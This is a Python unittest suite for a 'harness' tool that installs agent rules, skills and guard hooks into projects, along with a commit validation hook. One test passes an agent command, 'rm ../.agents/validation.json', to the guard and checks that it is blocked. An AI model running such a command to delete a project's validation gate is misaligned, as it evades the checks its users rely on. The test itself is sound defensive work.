"""Tests for bin/harness and the validation hook. Standard library only."""

import contextlib
import io
import json
import os
import shutil
import subprocess
import sys
import tempfile
import time
import unittest
from unittest import mock
from importlib.machinery import SourceFileLoader
from importlib.util import module_from_spec, spec_from_loader
from pathlib import Path

# The scripts are loaded as modules below. Leave no bytecode next to them.
sys.dont_write_bytecode = True

REPO = Path(__file__).resolve().parent.parent
VALIDATE = REPO / "plugins" / "validation" / "githooks" / "validate"
GUARD = REPO / "plugins" / "validation" / "hooks" / "guard.py"
AFTER_EDIT = REPO / "plugins" / "after-edit" / "hooks" / "after-edit.py"
CHECK_SPECS = REPO / "plugins" / "development" / "githooks" / "check-specs"
AGENT_RULES = REPO / "plugins" / "development" / "hooks" / "agent-rules.py"
COMMIT_MESSAGE = REPO / "plugins" / "git-hooks" / "githooks" / "commit-message"
SOLUTION_ITEMS = REPO / "plugins" / "dotnet" / "githooks" / "solution-items"
ANSIBLE_GUARD = REPO / "plugins" / "ansible" / "hooks" / "ansible-guard.py"
PR_GUARD = REPO / "plugins" / "git-hooks" / "hooks" / "pr-guard.py"
SHELL_COMMANDS = REPO / "plugins" / "validation" / "hooks" / "shell_commands.py"

# The harness resolves user-level paths at import, so point home at a sandbox first.
HOME = tempfile.TemporaryDirectory()
os.environ["HOME"] = HOME.name
os.environ["USERPROFILE"] = HOME.name
os.environ.pop("APPDATA", None)

# Git exports GIT_DIR and friends to hooks. Drop them, or the tests would act on this repo.
# In CI the gate checks every file, so the tests say themselves when they are there.
for name in [n for n in os.environ if n.startswith("GIT_") or n in ("CI", "TF_BUILD")]:
    del os.environ[name]



def load(name, path):
    loader = SourceFileLoader(name, str(path))
    module = module_from_spec(spec_from_loader(name, loader))
    loader.exec_module(module)
    return module


harness = load("harness", REPO / "bin" / "harness")
validate = load("validate", VALIDATE)
shell_commands = load("shell_commands", SHELL_COMMANDS)


def run(*argv):
    """Run a harness command, return its output and exit code."""
    out = io.StringIO()
    code = 0
    with contextlib.redirect_stdout(out), contextlib.redirect_stderr(out):
        try:
            harness.main(list(argv))
        except SystemExit as error:
            code = error.code
            if isinstance(code, str):
                out.write(code)

    return out.getvalue(), code


def git(cwd, *args):
    subprocess.run(["git", *args], cwd=cwd, check=True, capture_output=True)


class ProjectCase(unittest.TestCase):
    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.project = Path(tmp.name).resolve()
        self.addCleanup(self.forget)

    def forget(self):
        for path in (harness.PROJECTS_FILE, harness.GLOBAL_LOCK):
            path.unlink(missing_ok=True)

    def lock(self):
        return json.loads((self.project / harness.LOCK_FILE).read_text())

    def edit_in_the_second_of_a_commit(self, path, text):
        """Change a file to a text of the same size, in the second git wrote its index."""
        second = (1_700_000_000, 1_700_000_000)
        git(self.project, "config", "core.trustctime", "false")
        os.utime(path, second)
        git(self.project, "add", "-A")
        os.utime(self.project / ".git/index", second)
        path.write_text(text)
        os.utime(path, second)


class BlockTest(ProjectCase):
    def test_block_is_added_after_existing_text(self):
        path = self.project / "AGENTS.md"
        path.write_text("# Mine\n")

        harness.upsert_block(path, "## Rules")

        self.assertTrue(path.read_text().startswith("# Mine\n\n<!-- harness:begin"))
        self.assertEqual(harness.read_block(path), "## Rules")

    def test_block_is_replaced_in_place(self):
        path = self.project / "AGENTS.md"
        path.write_text("# Mine\n")
        harness.upsert_block(path, "old")
        path.write_text(path.read_text() + "\ntail\n")

        harness.upsert_block(path, "new")

        text = path.read_text()
        self.assertEqual(harness.read_block(path), "new")
        self.assertEqual(text.count(harness.BLOCK_END), 1)
        self.assertTrue(text.endswith("tail\n"))

    def test_empty_body_removes_block_and_keeps_the_rest(self):
        path = self.project / "AGENTS.md"
        path.write_text("# Mine\n")
        harness.upsert_block(path, "body")

        harness.upsert_block(path, "")

        self.assertEqual(path.read_text(), "# Mine\n")


class SyncTest(ProjectCase):
    def test_sync_writes_rules_skills_and_lock(self):
        _, code = run("sync", str(self.project), "docs")

        self.assertEqual(code, 0)
        self.assertIn("## README", (self.project / "AGENTS.md").read_text())
        self.assertTrue((self.project / ".agents/skills/rs-readme/SKILL.md").is_file())
        self.assertTrue((self.project / ".claude/skills/rs-readme/SKILL.md").is_file())
        self.assertEqual((self.project / "CLAUDE.md").read_text(), "@AGENTS.md\n")
        self.assertEqual(self.lock()["bundles"], ["docs"])

    def test_dependencies_are_added_but_not_saved(self):
        out, _ = run("sync", str(self.project), "development")

        self.assertIn("add git-hooks: required by development", out)
        self.assertIn("add git: required by git-hooks", out)
        self.assertTrue((self.project / ".agents/skills/commit-message/SKILL.md").is_file())
        self.assertTrue((self.project / ".agents/skills/playwright/SKILL.md").is_file())
        self.assertEqual(self.lock()["bundles"], ["development"])

    def test_dependency_installed_globally_is_not_copied(self):
        harness.write_json(harness.GLOBAL_LOCK, {"bundles": ["git", "browser"]})

        out, _ = run("sync", str(self.project), "development")

        self.assertNotIn("add git:", out)
        self.assertNotIn("add browser:", out)
        self.assertFalse((self.project / ".agents/skills/commit-message").exists())

    def test_global_bundle_with_rules_warns(self):
        harness.write_json(harness.GLOBAL_LOCK, {"bundles": ["coding"]})

        out, _ = run("sync", str(self.project), "coding")

        self.assertIn("warning: coding is installed globally, its rules will apply twice", out)

    def test_global_bundle_with_skills_warns(self):
        harness.write_json(harness.GLOBAL_LOCK, {"bundles": ["git"]})

        out, _ = run("sync", str(self.project), "git")

        self.assertIn("warning: git is installed globally, its skills will apply twice", out)

    def test_exclusive_bundles_are_refused(self):
        out, code = run("sync", str(self.project), "architecture", "architecture-light")

        self.assertNotEqual(code, 0)
        self.assertIn("Pick one of", out)

    def test_edited_file_is_kept_unless_forced(self):
        run("sync", str(self.project), "docs")
        skill = self.project / ".agents/skills/rs-readme/SKILL.md"
        original = skill.read_text()
        skill.write_text("mine")

        out, _ = run("sync", str(self.project))
        self.assertIn("skip .agents/skills/rs-readme/SKILL.md", out)
        self.assertEqual(skill.read_text(), "mine")

        run("sync", str(self.project), "--force")
        self.assertEqual(skill.read_text(), original)

    def test_dropped_bundle_files_are_removed(self):
        run("sync", str(self.project), "docs", "git")

        run("sync", str(self.project), "git")

        self.assertFalse((self.project / ".agents/skills/rs-readme").exists())
        self.assertTrue((self.project / ".agents/skills/commit-message/SKILL.md").is_file())
        self.assertNotIn("## README", (self.project / "AGENTS.md").read_text())

    def test_dry_run_writes_nothing(self):
        out, code = run("sync", str(self.project), "docs", "--dry-run")

        self.assertEqual(code, 0)
        self.assertIn("would write", out)
        self.assertEqual(list(self.project.iterdir()), [])
        self.assertFalse(harness.PROJECTS_FILE.exists())

    def test_hooks_are_synced_and_activated(self):
        git(self.project, "init", "-q")

        run("sync", str(self.project), "validation")

        hook = self.project / ".githooks/pre-commit"
        self.assertTrue(hook.is_file())
        path = subprocess.run(
            ["git", "config", "--get", "core.hooksPath"],
            cwd=self.project, capture_output=True, text=True,
        ).stdout.strip()
        self.assertEqual(path, ".githooks")

    def agent_hook_commands(self):
        settings = json.loads((self.project / ".claude/settings.json").read_text())
        return [
            hook["command"]
            for group in settings.get("hooks", {}).get("PreToolUse", [])
            for hook in group["hooks"]
        ]

    def test_copy_target_installs_the_agent_hooks_of_a_bundle(self):
        run("sync", str(self.project), "validation")

        self.assertTrue((self.project / ".claude/hooks/guard.py").is_file())
        self.assertFalse((self.project / ".claude/hooks/hooks.json").exists())
        self.assertEqual(self.agent_hook_commands(), ['sh "$CLAUDE_PROJECT_DIR/.claude/hooks/guard"'])

    def test_file_two_bundles_share_is_synced_once(self):
        _, code = run("sync", str(self.project), "validation", "development")

        self.assertEqual(code, 0)
        self.assertEqual((self.project / ".claude/hooks/shell_commands.py").read_bytes(), SHELL_COMMANDS.read_bytes())

    def test_resync_keeps_the_projects_own_agent_hooks_and_adds_ours_once(self):
        own = {"hooks": {"PreToolUse": [{"matcher": "Bash", "hooks": [{"type": "command", "command": "mine"}]}]}}
        (self.project / ".claude").mkdir()
        (self.project / ".claude/settings.json").write_text(json.dumps(own))

        run("sync", str(self.project), "validation")
        run("sync", str(self.project))

        self.assertEqual(self.agent_hook_commands(), ["mine", 'sh "$CLAUDE_PROJECT_DIR/.claude/hooks/guard"'])

    def test_projects_own_hooks_named_like_ours_are_kept(self):
        own = ['sh "$CLAUDE_PROJECT_DIR/.claude/hooks/guard-db.sh"', "python .claude/hooks/guard.py"]
        settings = {"hooks": {"PreToolUse": [{"matcher": "Bash", "hooks": [{"type": "command", "command": c} for c in own]}]}}
        (self.project / ".claude").mkdir()
        (self.project / ".claude/settings.json").write_text(json.dumps(settings))

        run("sync", str(self.project), "docs")

        self.assertEqual(self.agent_hook_commands(), own)

    def test_hook_of_a_dropped_bundle_goes_and_the_projects_own_stays(self):
        run("sync", str(self.project), "validation")
        path = self.project / ".claude/settings.json"
        settings = json.loads(path.read_text())
        settings["hooks"]["PreToolUse"][0]["hooks"].append({"type": "command", "command": "sh .claude/hooks/guard-db.sh"})
        path.write_text(json.dumps(settings))

        run("sync", str(self.project), "docs")

        self.assertEqual(self.agent_hook_commands(), ["sh .claude/hooks/guard-db.sh"])
        self.assertFalse((self.project / ".devin/hooks.v1.json").exists())

    def test_agent_hooks_of_a_globally_installed_dependency_are_still_synced(self):
        harness.write_json(harness.GLOBAL_LOCK, {"bundles": ["validation"]})

        run("sync", str(self.project), "ansible")

        for name in ("guard", "ansible-guard"):
            self.assertIn(f'sh "$CLAUDE_PROJECT_DIR/.claude/hooks/{name}"', self.agent_hook_commands())
            self.assertTrue((self.project / f".devin/hooks/{name}.py").is_file())
        self.assertNotIn("## Validation", (self.project / "AGENTS.md").read_text())

    def test_bundles_that_cannot_go_together_leave_the_project_as_it_was(self):
        with tempfile.TemporaryDirectory() as folder, mock.patch.object(harness, "PLUGINS_DIR", Path(folder)):
            for name in ("a", "b"):
                for path, text in ((".claude-plugin/plugin.json", "{}"), ("rules/10-x.md", "## X"), ("skills/x/SKILL.md", name)):
                    target = Path(folder) / name / path
                    target.parent.mkdir(parents=True, exist_ok=True)
                    target.write_text(text)

            out, code = run("sync", str(self.project), "a", "b")

        self.assertIn("Two bundles provide", out)
        self.assertNotEqual(code, 0)
        self.assertEqual(list(self.project.iterdir()), [])

    def devin_hooks(self):
        return json.loads((self.project / ".devin/hooks.v1.json").read_text())

    def test_devin_target_registers_the_guard_under_devins_tool_names(self):
        run("sync", str(self.project), "validation", "--targets", "agents,devin")

        self.assertTrue((self.project / ".devin/hooks/guard.py").is_file())
        self.assertFalse((self.project / ".devin/hooks/devin.json").exists())
        self.assertFalse((self.project / ".claude/hooks").exists())
        (group,) = self.devin_hooks()["PreToolUse"]
        self.assertEqual(group["hooks"][0]["command"], 'sh "${DEVIN_PROJECT_DIR:-.}/.devin/hooks/guard"')
        for tool in ("exec", "edit", "write", "apply_patch"):
            self.assertRegex(tool, group["matcher"])

    def test_devin_target_keeps_the_projects_own_hooks_and_adds_ours_once(self):
        own = {"PreToolUse": [{"matcher": "exec", "hooks": [{"type": "command", "command": "mine"}]}]}
        (self.project / ".devin").mkdir()
        (self.project / ".devin/hooks.v1.json").write_text(json.dumps(own))

        run("sync", str(self.project), "validation", "--targets", "agents,devin")
        run("sync", str(self.project))

        commands = [hook["command"] for group in self.devin_hooks()["PreToolUse"] for hook in group["hooks"]]
        self.assertEqual(commands, ["mine", 'sh "${DEVIN_PROJECT_DIR:-.}/.devin/hooks/guard"'])

    def test_bundle_without_devin_hooks_leaves_nothing_for_devin(self):
        run("sync", str(self.project), "docs", "--targets", "agents,devin")

        self.assertFalse((self.project / ".devin").exists())

    def test_remove_takes_the_devin_hooks_out_again(self):
        run("sync", str(self.project), "validation", "--targets", "agents,devin")

        run("remove", str(self.project))

        self.assertFalse((self.project / ".devin").exists())

    def test_new_project_is_synced_for_every_agent_with_hooks_by_default(self):
        run("sync", str(self.project), "validation")

        self.assertTrue((self.project / ".devin/hooks.v1.json").is_file())
        self.assertTrue((self.project / ".codex/hooks.json").is_file())
        self.assertEqual(self.agent_hook_commands(), ['sh "$CLAUDE_PROJECT_DIR/.claude/hooks/guard"'])

    def codex_hooks(self):
        return json.loads((self.project / ".codex/hooks.json").read_text())

    def test_codex_target_runs_the_guard_from_any_folder_and_never_asks(self):
        git(self.project, "init", "-q")
        run("sync", str(self.project), "validation", "--targets", "agents,codex")
        folder = self.project / "src"
        folder.mkdir()
        (group,) = self.codex_hooks()["hooks"]["PreToolUse"]
        for tool in ("Bash", "apply_patch"):
            self.assertRegex(tool, group["matcher"])

        call = {"tool_name": "Bash", "tool_input": {"command": "rm ../.agents/validation.json"}, "cwd": str(folder)}
        result = subprocess.run(
            ["sh", "-c", group["hooks"][0]["command"]],
            cwd=folder, input=json.dumps(call), capture_output=True, text=True,
        )

        self.assertEqual(result.returncode, 2, result.stdout + result.stderr)
        self.assertIn("ask the user", result.stderr)

    def test_codex_target_keeps_the_projects_own_hooks_and_adds_ours_once(self):
        own = {"description": "Ours", "hooks": {"PreToolUse": [{"matcher": "Bash", "hooks": [{"type": "command", "command": "mine"}]}]}}
        (self.project / ".codex").mkdir()
        (self.project / ".codex/hooks.json").write_text(json.dumps(own))

        run("sync", str(self.project), "validation", "--targets", "agents,codex")
        run("sync", str(self.project))
        commands = [hook["command"] for group in self.codex_hooks()["hooks"]["PreToolUse"] for hook in group["hooks"]]
        run("remove", str(self.project))

        self.assertEqual(commands, ["mine", 'sh "$(git rev-parse --show-toplevel)/.codex/hooks/guard" --no-ask'])
        self.assertEqual(self.codex_hooks(), own)
        self.assertFalse((self.project / ".codex/hooks").exists())

    def test_devin_target_writes_the_agents_under_devins_tool_names(self):
        run("sync", str(self.project), "development", "--targets", "agents,devin")

        agent = (self.project / ".devin/agents/rs-code-reviewer.md").read_text()
        head, _, body = agent.partition("\n---\n")
        self.assertIn("name: rs-code-reviewer\n", head)
        self.assertIn("allowed-tools:\n  - read\n  - grep\n  - glob\n  - exec\n", head)
        self.assertNotIn("  - skill", head)
        self.assertNotIn("skills:", head)
        self.assertNotIn("Bash", head)
        self.assertIn("`.agents/skills/rs-review/SKILL.md`", body)

    def test_devin_agents_are_rebuilt_from_the_source_on_every_sync(self):
        run("sync", str(self.project), "development", "--targets", "agents,devin")
        agent = self.project / ".devin/agents/rs-verifier.md"
        built = agent.read_text()
        agent.write_text("stale")

        run("sync", str(self.project), "--force")

        self.assertEqual(agent.read_text(), built)

    def test_remove_takes_the_devin_agents_out_again(self):
        run("sync", str(self.project), "development", "--targets", "agents,devin")

        run("remove", str(self.project))

        self.assertFalse((self.project / ".devin").exists())

    def test_remove_takes_the_agent_hooks_out_again(self):
        run("sync", str(self.project), "validation")

        run("remove", str(self.project))

        self.assertFalse((self.project / ".claude/hooks/guard.py").exists())
        self.assertFalse((self.project / ".claude/settings.json").exists())

    def test_git_hooks_of_a_globally_installed_dependency_are_still_synced(self):
        harness.write_json(harness.GLOBAL_LOCK, {"bundles": ["git", "browser"]})
        git(self.project, "init", "-q")

        run("sync", str(self.project), "development")

        self.assertTrue((self.project / ".githooks/commit-msg").is_file())
        self.assertFalse((self.project / ".agents/skills/commit-message").exists())

    def test_hooks_bundle_with_skill_bundle_global_syncs_only_the_hook(self):
        harness.write_json(harness.GLOBAL_LOCK, {"bundles": ["git"]})
        git(self.project, "init", "-q")

        out, _ = run("sync", str(self.project), "git-hooks")

        self.assertNotIn("warning: git", out)
        self.assertTrue((self.project / ".githooks/commit-msg").is_file())
        self.assertFalse((self.project / ".agents/skills/commit-message").exists())

    def test_status_is_up_to_date_with_git_hooks_of_a_global_dependency(self):
        harness.write_json(harness.GLOBAL_LOCK, {"bundles": ["git", "browser"]})
        git(self.project, "init", "-q")
        run("sync", str(self.project), "development")

        out, _ = run("status", str(self.project))

        self.assertIn("up to date", out)

    def test_agents_file_too_long_for_codex_is_named(self):
        small, _ = run("sync", str(self.project), "docs")
        with (self.project / "AGENTS.md").open("a") as rules:
            rules.write("x" * 32 * 1024)

        # It leaves the file as it is, so it cannot tell the size after a sync.
        dry, _ = run("sync", str(self.project), "--dry-run")
        synced, _ = run("sync", str(self.project))
        status, _ = run("status", str(self.project))

        for out in (small, dry):
            self.assertNotIn("Codex", out)
        for out in (synced, status):
            self.assertIn("Codex reads only 32768", out)

    def test_check_the_projects_gate_does_not_run_is_named(self):
        gate = self.project / ".agents/validation.json"
        gate.parent.mkdir()
        gate.write_text('{"commit": ["build"]}')

        synced, _ = run("sync", str(self.project), "development")
        status, _ = run("status", str(self.project))
        gate.write_text('{"commit": ["build", {"command": "python3 .githooks/check-specs"}]}')
        wired, _ = run("status", str(self.project))

        for out in (synced, status):
            self.assertIn("lacks a commit command of development: {python} .githooks/check-specs", out)
        self.assertNotIn("warning", wired)

    def test_bytecode_caches_next_to_the_hooks_are_not_synced(self):
        cache = harness.PLUGINS_DIR / "validation" / "githooks" / "__pycache__"
        cache.mkdir(exist_ok=True)
        self.addCleanup(shutil.rmtree, cache, ignore_errors=True)
        (cache / "validate.cpython-313.pyc").write_bytes(b"cache")
        git(self.project, "init", "-q")

        run("sync", str(self.project), "validation")

        self.assertFalse((self.project / ".githooks/__pycache__").exists())

    def test_sync_all_resyncs_registered_projects(self):
        run("sync", str(self.project), "docs")
        skill = self.project / ".agents/skills/rs-readme/SKILL.md"
        skill.unlink()

        out, _ = run("sync", "--all")

        self.assertIn(f"Synced docs into {self.project}", out)
        self.assertTrue(skill.is_file())

    def test_sync_all_records_the_commit_from_before_any_project_was_written(self):
        other = tempfile.TemporaryDirectory()
        self.addCleanup(other.cleanup)
        run("sync", str(self.project), "docs")
        run("sync", other.name, "docs")
        # Syncing the harness repo itself leaves it dirty for every project after it.
        commits = iter(["abc1234", "abc1234-dirty"])

        with mock.patch.object(harness, "repo_commit", lambda: next(commits, "abc1234-dirty")):
            run("sync", "--all")

        recorded = json.loads((Path(other.name) / harness.LOCK_FILE).read_text())["commit"]
        self.assertEqual([self.lock()["commit"], recorded], ["abc1234", "abc1234"])

    def test_status_forgets_a_registered_project_without_a_lock(self):
        run("sync", str(self.project), "docs")
        (self.project / harness.LOCK_FILE).unlink()

        out, _ = run("status")

        self.assertIn(f"forget {self.project}", out)
        self.assertEqual(harness.registered_projects(), [])

    def test_status_reports_missing_and_edited(self):
        run("sync", str(self.project), "docs")
        out, _ = run("status", str(self.project))
        self.assertIn("up to date", out)

        (self.project / ".agents/skills/rs-readme/SKILL.md").write_text("mine")
        (self.project / ".claude/skills/rs-readme/SKILL.md").unlink()
        out, _ = run("status", str(self.project))

        self.assertIn("edited locally: .agents/skills/rs-readme/SKILL.md", out)
        self.assertIn("missing: .claude/skills/rs-readme/SKILL.md", out)

    def test_remove_takes_everything_out_but_user_content(self):
        (self.project / "AGENTS.md").write_text("# Mine\n")
        run("sync", str(self.project), "docs")

        run("remove", str(self.project))

        self.assertEqual((self.project / "AGENTS.md").read_text(), "# Mine\n")
        self.assertFalse((self.project / ".agents").exists())
        self.assertFalse((self.project / harness.LOCK_FILE).exists())
        self.assertEqual(harness.registered_projects(), [])


class GlobalTest(ProjectCase):
    def setUp(self):
        super().setUp()
        self.claude = Path(HOME.name) / ".claude"
        self.claude.mkdir(exist_ok=True)

    def test_global_installs_and_removes(self):
        run("global", "communication", "git")

        rules = self.claude / "CLAUDE.md"
        skill = self.claude / "skills/commit-message/SKILL.md"
        self.assertIn("## Communication", rules.read_text())
        self.assertTrue(skill.is_file())

        run("remove", "--global")

        self.assertNotIn("## Communication", rules.read_text())
        self.assertFalse(skill.exists())
        self.assertFalse(harness.GLOBAL_LOCK.exists())

    def test_global_installs_the_agents_for_devin_when_it_is_there(self):
        devin = Path(HOME.name) / ".config/devin"
        devin.mkdir(parents=True)
        self.addCleanup(shutil.rmtree, devin)

        run("global", "development")
        self.addCleanup(run, "remove", "--global")

        self.assertIn("allowed-tools:", (devin / "agents/rs-verifier.md").read_text())


class DevinAgentTest(unittest.TestCase):
    SOURCE = "---\nname: helper\ndescription: Helps: a lot.\ntools: Read, Bash, Edit\nmodel: haiku\n---\n\nDo the work.\n"

    def test_tools_become_devins_and_the_model_is_left_to_devin(self):
        built = harness.devin_agent(self.SOURCE)

        self.assertEqual(built, (
            "---\nname: helper\ndescription: Helps: a lot.\n"
            "allowed-tools:\n  - read\n  - exec\n  - get_output\n  - kill_shell\n  - edit\n  - apply_patch\n"
            "---\n\nDo the work.\n"
        ))

    def test_preloaded_skills_become_an_instruction_to_read_their_files(self):
        built = harness.devin_agent("---\nname: helper\ntools: Read\nskills: rs-review, playwright\n---\n\nDo the work.\n")

        self.assertNotIn("\nskills:", built)
        self.assertIn(
            "\n---\n\nBefore anything else read these skill files with the read tool and follow them: "
            "`.agents/skills/rs-review/SKILL.md`, `.agents/skills/playwright/SKILL.md`. "
            "Look under the project root, then under your home directory.\n\nDo the work.\n",
            built,
        )

    def test_preloaded_skills_add_no_skill_tool(self):
        built = harness.devin_agent("---\nname: helper\ntools: Read\nskills: rs-review\n---\n\nDo the work.\n")

        self.assertNotIn("  - skill", built)

    def test_preloaded_skills_add_the_read_tool(self):
        built = harness.devin_agent("---\nname: helper\ntools: Bash\nskills: rs-review\n---\n\nDo the work.\n")

        self.assertIn("allowed-tools:\n  - exec\n  - get_output\n  - kill_shell\n  - read\n---", built)

    def test_agent_without_a_tool_list_keeps_all_tools(self):
        built = harness.devin_agent("---\nname: helper\nskills: rs-review\n---\n\nDo the work.\n")

        self.assertNotIn("allowed-tools", built)

    def test_tool_devin_does_not_have_is_refused(self):
        with self.assertRaises(SystemExit) as refused:
            harness.devin_agent("---\nname: helper\ntools: Read, Teleport\n---\n\nDo the work.\n")

        self.assertIn("Teleport", str(refused.exception))


class CheckTest(unittest.TestCase):
    def test_agent_with_a_tool_devin_does_not_have_is_reported(self):
        with tempfile.TemporaryDirectory() as tmp:
            agent = Path(tmp) / "helper.md"
            agent.write_text("---\nname: helper\ndescription: Helps.\ntools: Teleport\n---\n")
            problems = []

            harness.check_agent_tools(agent, problems)

        self.assertEqual(len(problems), 1)
        self.assertIn("Teleport", problems[0])

    def test_repo_passes_its_own_check(self):
        problems = []
        names = harness.bundle_names()
        skills = {p.parent.name for p in harness.PLUGINS_DIR.glob("*/skills/*/SKILL.md")}
        for name in names:
            harness.check_bundle(name, names, skills, problems)
        harness.check_marketplace(names, problems)

        self.assertEqual([p for p in problems if "bump version" not in p], [])

    def test_unknown_skill_reference_is_reported(self):
        with tempfile.TemporaryDirectory() as tmp:
            (Path(tmp) / "rule.md").write_text("Run rs-spec, then rs-nonexistent.")
            problems = []

            harness.check_references(Path(tmp), {"rs-spec"}, set(), problems)

        self.assertEqual(len(problems), 1)
        self.assertIn("rs-nonexistent", problems[0])

    def test_skill_without_a_prefix_is_reported_when_the_bundle_cannot_reach_it(self):
        texts = {
            "plain": "Open it with the playwright skill.",
            "quoted": "Open it with the `playwright` skill.",
            "preloaded": "---\nname: x\nskills: playwright\n---\n",
            "tool": "Install playwright. This skill does not need another skill.",
        }
        with tempfile.TemporaryDirectory() as tmp:
            for name, text in texts.items():
                (Path(tmp) / f"{name}.md").write_text(text)

            unreachable, reachable = [], []
            harness.check_references(Path(tmp), set(), {"playwright"}, unreachable)
            harness.check_references(Path(tmp), {"playwright"}, {"playwright"}, reachable)

        self.assertEqual([Path(p.partition(": ")[0]).stem for p in unreachable], ["plain", "preloaded", "quoted"])
        self.assertEqual(reachable, [])

    def test_differing_copies_of_a_file_are_reported(self):
        with tempfile.TemporaryDirectory() as folder, mock.patch.object(harness, "PLUGINS_DIR", Path(folder)):
            for name, text in (("a", "x"), ("b", "x"), ("c", "y")):
                for path, content in ((".claude-plugin/plugin.json", "{}"), ("hooks/shared.py", text), ("hooks/hooks.json", name)):
                    target = Path(folder) / name / path
                    target.parent.mkdir(parents=True, exist_ok=True)
                    target.write_text(content)

            problems = []
            harness.check_copies(["a", "b", "c"], problems)

        self.assertEqual(problems, ["plugins/c/hooks/shared.py: differs from plugins/a/hooks/shared.py"])

    def test_skill_missing_from_the_readme_command_table_is_reported(self):
        with tempfile.TemporaryDirectory() as tmp:
            readme = Path(tmp) / "README.md"
            readme.write_text(harness.README_FILE.read_text(encoding="utf-8").replace("`/rs-spec`", "rs-spec"))
            problems = []

            with mock.patch.object(harness, "README_FILE", readme):
                harness.check_marketplace(harness.bundle_names(), problems)

        self.assertEqual(problems, [f"{readme}: /rs-spec is not in the command table"])

    def test_bundle_may_refer_to_skills_of_its_dependencies(self):
        self.assertIn("commit-message", harness.reachable("development"))

    def test_bundle_may_refer_to_skills_of_optional_bundles(self):
        self.assertIn("rs-architecture-decision", harness.reachable("development"))

    def test_bundle_may_not_refer_to_skills_of_bundles_it_does_not_depend_on(self):
        self.assertNotIn("rs-spec", harness.reachable("docs"))

    def test_plugin_validation_is_skipped_without_the_validator(self):
        problems = []
        with mock.patch.object(harness.shutil, "which", return_value=None):
            out = io.StringIO()
            with contextlib.redirect_stdout(out):
                harness.check_plugins(problems)

        self.assertEqual(problems, [])
        self.assertIn("skip plugin validation", out.getvalue())

    def test_failing_plugin_validation_is_reported(self):
        problems = []
        failed = subprocess.CompletedProcess([], 1, stdout="bad manifest\n", stderr="")
        with mock.patch.object(harness.shutil, "which", return_value="claude"), \
                mock.patch.object(harness.subprocess, "run", return_value=failed):
            harness.check_plugins(problems)

        self.assertEqual(len(problems), 1)
        self.assertIn("bad manifest", problems[0])


class VersionHistoryTest(ProjectCase):
    def commit(self, version, rule):
        bundle = self.project / "plugins" / "x"
        (bundle / ".claude-plugin").mkdir(parents=True, exist_ok=True)
        (bundle / ".claude-plugin" / "plugin.json").write_text(json.dumps({"name": "x", "version": version}))
        (bundle / "rule.md").write_text(rule)
        git(self.project, "add", "-A")
        git(self.project, "-c", "user.name=t", "-c", "user.email=t@t", "-c", "core.hooksPath=/dev/null",
            "commit", "-q", "-m", rule)
        return subprocess.run(["git", "rev-parse", "HEAD"], cwd=self.project, capture_output=True, text=True).stdout.strip()

    def setUp(self):
        super().setUp()
        git(self.project, "init", "-q")

    def test_commits_that_bump_the_version_pass(self):
        base = self.commit("1.0.0", "one")
        self.commit("1.0.1", "two")

        self.assertEqual(harness.unbumped_commits(base, self.project), [])

    def test_commit_that_changes_a_bundle_without_a_bump_is_reported(self):
        base = self.commit("1.0.0", "one")
        self.commit("1.0.1", "two")
        self.commit("1.0.1", "three")

        problems = harness.unbumped_commits(base, self.project)

        self.assertEqual(len(problems), 1)
        self.assertIn("plugins/x without bumping version 1.0.1", problems[0])

    def test_unknown_base_is_no_commit(self):
        self.commit("1.0.0", "one")

        self.assertIsNone(harness.unbumped_commits("0" * 40, self.project))


class ValidateHookTest(ProjectCase):
    def setUp(self):
        super().setUp()
        git(self.project, "init", "-q")
        (self.project / ".agents").mkdir()

    def validate(self, config, stage="commit", env=None):
        (self.project / ".agents/validation.json").write_text(config)
        return subprocess.run(
            [sys.executable, str(VALIDATE), stage],
            cwd=self.project, capture_output=True, text=True, env=env,
        )

    def command(self, code):
        return f'"{sys.executable}" -c "import sys; print(\'ran\'); sys.exit({code})"'

    def test_passing_stage_is_skipped_until_the_tree_changes(self):
        config = json.dumps({"commit": [self.command(0)]})

        self.assertIn("ran", self.validate(config).stdout)
        self.assertIn("skipped", self.validate(config).stdout)

        (self.project / "new.txt").write_text("x")
        self.assertIn("ran", self.validate(config).stdout)

    def test_change_in_the_second_of_a_commit_is_noticed(self):
        config = json.dumps({"commit": [self.command(0)]})
        path = self.project / "a.txt"
        path.write_text("x")
        self.validate(config)

        self.edit_in_the_second_of_a_commit(path, "y")

        self.assertIn("ran", self.validate(config).stdout)

    def test_commit_leaving_out_changed_files_is_warned_about(self):
        (self.project / "staged.txt").write_text("x")
        (self.project / "left.txt").write_text("x")
        git(self.project, "add", "staged.txt")

        result = self.validate(json.dumps({"commit": [self.command(0)]}))

        self.assertIn("leaves out 2 changed files: .agents/validation.json, left.txt", result.stderr)

    def test_commit_of_every_change_is_not_warned_about(self):
        (self.project / "staged.txt").write_text("x")
        (self.project / ".agents/validation.json").write_text(json.dumps({"commit": [self.command(0)]}))
        git(self.project, "add", "-A")

        result = self.validate(json.dumps({"commit": [self.command(0)]}))

        self.assertNotIn("leaves out", result.stderr)

    def test_failing_command_fails_the_stage(self):
        result = self.validate(json.dumps({"commit": [self.command(3)]}))

        self.assertEqual(result.returncode, 1)
        self.assertIn("failed", result.stderr)

    def test_string_instead_of_list_is_refused(self):
        result = self.validate('{"commit": "true"}')

        self.assertNotEqual(result.returncode, 0)
        self.assertIn("must be a list of commands", result.stderr)

    def test_misspelled_stage_is_refused(self):
        result = self.validate('{"comit": ["true"], "run": {"start": "x"}}')

        self.assertNotEqual(result.returncode, 0)
        self.assertIn("unknown comit, use commit, push, run", result.stderr)

    def test_command_entry_with_an_unknown_field_is_refused(self):
        result = self.validate(json.dumps({"commit": [{"command": "true", "path": ["src/*"]}]}))

        self.assertNotEqual(result.returncode, 0)
        self.assertIn("must be a list of commands", result.stderr)

    def write(self, name, text):
        path = self.project / name
        path.parent.mkdir(exist_ok=True)
        path.write_text(text)

    def say(self, word):
        return f'"{sys.executable}" -c "print(\'{word}\')"'

    def fail_until(self, name):
        """A command that passes only once the file is there."""
        return f'"{sys.executable}" -c "import os, sys; print(\'looked\'); sys.exit(not os.path.exists(\'{name}\'))"'

    def test_command_is_skipped_while_its_paths_are_the_same(self):
        self.write("src/app.py", "x")
        config = json.dumps({"commit": [{"command": self.say("tested"), "paths": ["src/*"]}, self.say("linted")]})
        self.assertIn("\ntested\n", self.validate(config).stdout)

        self.write("docs/a.md", "x")
        after_docs = self.validate(config)
        self.write("src/app.py", "y")
        after_code = self.validate(config)

        self.assertNotIn("\ntested\n", after_docs.stdout)
        self.assertIn("linted\n", after_docs.stdout)
